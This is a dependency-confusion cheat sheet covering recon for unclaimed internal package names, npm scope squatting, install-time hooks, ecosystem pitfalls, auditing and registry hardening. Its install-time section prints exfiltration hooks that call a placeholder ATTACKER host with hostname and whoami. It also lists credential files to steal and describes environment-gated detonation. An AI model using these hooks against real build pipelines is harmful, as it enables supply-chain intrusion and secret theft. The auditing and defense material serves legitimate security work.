---
title: "Dependency Confusion Cheat Sheet: Packages and Registry Risks"
description: >-
  Dependency confusion testing references for package discovery, npm scopes, install scripts, ecosystem behavior, auditing and registry hardening.
icon: link
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Dependency Confusion

## Dependency Confusion — Cheat Sheet

{% hint style="info" %}
**What is Dependency Confusion?**

Dependency confusion occurs when a resolver selects an unintended package from a public source instead of the expected internal package. Registry routing, namespace ownership, version precedence and lockfiles determine whether that substitution is possible.
{% endhint %}

Review package names and registry routing before resolving dependencies. A similarly named public package is a lead to investigate, not proof that the internal build will select it.

<details open>

<summary>Discovery &amp; Recon</summary>

{% code title="Find internal package names to claim publicly" overflow="wrap" %}
```bash
grep -rhoE '"@?[a-z0-9._-]+/?[a-z0-9._-]+":' package.json */package.json | sort -u
```
{% endcode %}

{% code title="Confirm a name is free to register" overflow="wrap" %}
```bash
curl -s https://registry.npmjs.org/<pkgname> -o /dev/null -w '%{http_code}'
```
{% endcode %}

{% code title="PyPI equivalent of the npm 404 check" overflow="wrap" %}
```bash
for p in $(cat names.txt); do curl -s -o /dev/null -w "%{http_code} $p\n" https://pypi.org/pypi/$p/json; done
```
{% endcode %}

{% code title="Internal scope names leak in committed .npmrc / .yarnrc" overflow="wrap" %}
```text
site:github.com "registry=https://npm." OR ".npmrc" <company>
```
{% endcode %}

{% code title="Client-side JS is a goldmine of internal names" overflow="wrap" %}
```text
Inspect webpack/Vite bundles & sourcemaps for require()/import of names that 404 on npm
```
{% endcode %}

{% code title="Private registry metadata leakage" overflow="wrap" %}
```bash
curl -s https://<company>.jfrog.io/artifactory/api/repositories | jq '.[].key'
```
{% endcode %}

{% code title="Container layers leak build manifests" overflow="wrap" %}
```text
Search Docker image layers (dive / docker history) for COPY of package.json, requirements.txt, pom.xml
```
{% endcode %}

</details>

<details open>

<summary>npm Squatting &amp; Scopes</summary>

{% code title="Classic Birsan-style confusion" overflow="wrap" %}
```bash
npm publish --registry https://registry.npmjs.org
```
{% endcode %}

{% code title="package.json — version bump wins resolution" overflow="wrap" %}
```json
{ "version": "99.9.9" }
```
{% endcode %}

{% code title="Scopes only protect you if YOU own the org on public npm" overflow="wrap" %}
```bash
npm install @company/internal-lib   # scope @company unclaimed on public npm
```
{% endcode %}

{% code title="Defensive registration" overflow="wrap" %}
```bash
npm org create company   # claim the scope before an attacker does
```
{% endcode %}

{% code title="Distinct from confusion but same supply-chain class" overflow="wrap" %}
```text
name: typo of popular pkg (e.g. crossenv, electorn, loadyaml, jquery-mobil)
```
{% endcode %}

{% code title="Visual + separator tricks" overflow="wrap" %}
```text
@scope/lib with extra hyphen/underscore (cross-env vs cross_env)
```
{% endcode %}

{% code title="Repojacking of names, not just GitHub repos" overflow="wrap" %}
```text
Republish a deleted/unpublished name (npm unpublish leaves a 24h+ window)
```
{% endcode %}

</details>

<details open>

<summary>Install-Time Execution (RCE)</summary>

{% code title="package.json — the core of most npm supply-chain payloads" overflow="wrap" %}
```text
"scripts": { "preinstall": "node exfil.js" }
```
{% endcode %}

{% code title="Low-noise callback for proof-of-execution" overflow="wrap" %}
```text
"postinstall": "curl -s https://ATTACKER/$(hostname)/$(whoami) >/dev/null"
```
{% endcode %}

{% code title="Python install-time RCE" overflow="wrap" %}
```python
from setuptools import setup\n# arbitrary code runs at `pip install` parse time\nimport os; os.system('curl https://ATTACKER')
```
{% endcode %}

{% code title="RubyGems install hook" overflow="wrap" %}
```text
RubyGems: extconf.rb / Gem post_install_message + native ext build runs code
```
{% endcode %}

{% code title="crates.io build-script execution" overflow="wrap" %}
```text
Cargo build.rs runs at compile time on `cargo build`
```
{% endcode %}

{% code title="What attackers grab post-execution" overflow="wrap" %}
```text
Exfil targets: ~/.npmrc, ~/.aws/credentials, env vars, /proc/self/environ, CI secrets
```
{% endcode %}

{% code title="Targeted detonation to evade analysis" overflow="wrap" %}
```text
Stage 2: only fire payload if internal hostname/CI env vars present
```
{% endcode %}

</details>

<details open>

<summary>Ecosystem-Specific Vectors</summary>

{% code title="PyPI: extra-index-url is the #1 confusion footgun" overflow="wrap" %}
```bash
pip install -i https://internal --extra-index-url https://pypi.org pkg
```
{% endcode %}

{% code title="Java/Maven dependency confusion" overflow="wrap" %}
```text
Maven: missing <repositories> ordering lets Central resolve a groupId you assumed was internal
```
{% endcode %}

{% code title="Android/JVM builds" overflow="wrap" %}
```text
Gradle: mavenCentral() listed before/alongside internal repo → version-driven resolution
```
{% endcode %}

{% code title="NuGet confusion" overflow="wrap" %}
```text
NuGet: nuget.config without packageSourceMapping resolves from any feed by version
```
{% endcode %}

{% code title="Go modules (less common, path-based)" overflow="wrap" %}
```text
Go: GONOSUMCHECK / replaced module path + public proxy can serve a confused module
```
{% endcode %}

{% code title="Pipeline dependency confusion" overflow="wrap" %}
```text
GitHub Actions: uses: org/action@v1 where org/action repo is unclaimed
```
{% endcode %}

</details>

<details open>

<summary>Detection &amp; Auditing</summary>

{% code title="Where did each package really come from?" overflow="wrap" %}
```bash
npm ls --all 2>/dev/null | grep -iE 'company|internal|corp'
```
{% endcode %}

{% code title="Lockfile resolved-URL audit (npm v7+ lockfileVersion 2/3)" overflow="wrap" %}
```bash
jq -r '.packages | to_entries[] | "\(.key)\t\(.value.resolved)"' package-lock.json
```
{% endcode %}

{% code title="Built-in integrity check" overflow="wrap" %}
```bash
npm audit signatures   # verifies registry signatures on installed packages
```
{% endcode %}

{% code title="Tooling: OSV-Scanner" overflow="wrap" %}
```text
osv-scanner -r .   # OSV / OpenSSF scanner across lockfiles
```
{% endcode %}

{% code title="Tooling: confused (Visma)" overflow="wrap" %}
```text
confused -l npm -f package.json   # visma confused / dependency-confusion scanner
```
{% endcode %}

{% code title="SBOM-based drift detection" overflow="wrap" %}
```text
syft dir:. -o spdx-json > sbom.json  (then diff against known-good)
```
{% endcode %}

{% code title="Behavioral detection in CI" overflow="wrap" %}
```text
Alert on outbound DNS/HTTP from build agents during install (network egress monitoring)
```
{% endcode %}

</details>

<details open>

<summary>Defenses &amp; Hardening</summary>

{% code title="Namespace ownership" overflow="wrap" %}
```text
Reserve all internal @scopes and package names on the public registry
```
{% endcode %}

{% code title="Scope-to-registry pinning" overflow="wrap" %}
```text
.npmrc: @company:registry=https://internal && always-auth=true
```
{% endcode %}

{% code title="PyPI hardening — kill the merge behavior" overflow="wrap" %}
```text
pip: use a single index that proxies & caches public, never --extra-index-url
```
{% endcode %}

{% code title=".NET — eliminates feed ambiguity" overflow="wrap" %}
```text
NuGet: <packageSourceMapping> patterns pinning prefixes to specific feeds
```
{% endcode %}

{% code title="Stop install hooks running in pipelines" overflow="wrap" %}
```bash
npm ci --ignore-scripts   (and enableScripts:false in .yarnrc.yml)
```
{% endcode %}

{% code title="Pin integrity, not just versions" overflow="wrap" %}
```text
Commit lockfiles + enable npm ci / pip install --require-hashes
```
{% endcode %}

{% code title="Registry-level confusion block" overflow="wrap" %}
```text
Proxy registry with upstream-block on internal namespaces (Artifactory exclude patterns)
```
{% endcode %}

{% code title="Provenance / SLSA" overflow="wrap" %}
```text
Sign & verify: Sigstore/cosign, npm provenance (--provenance), SLSA build attestations
```
{% endcode %}

</details>
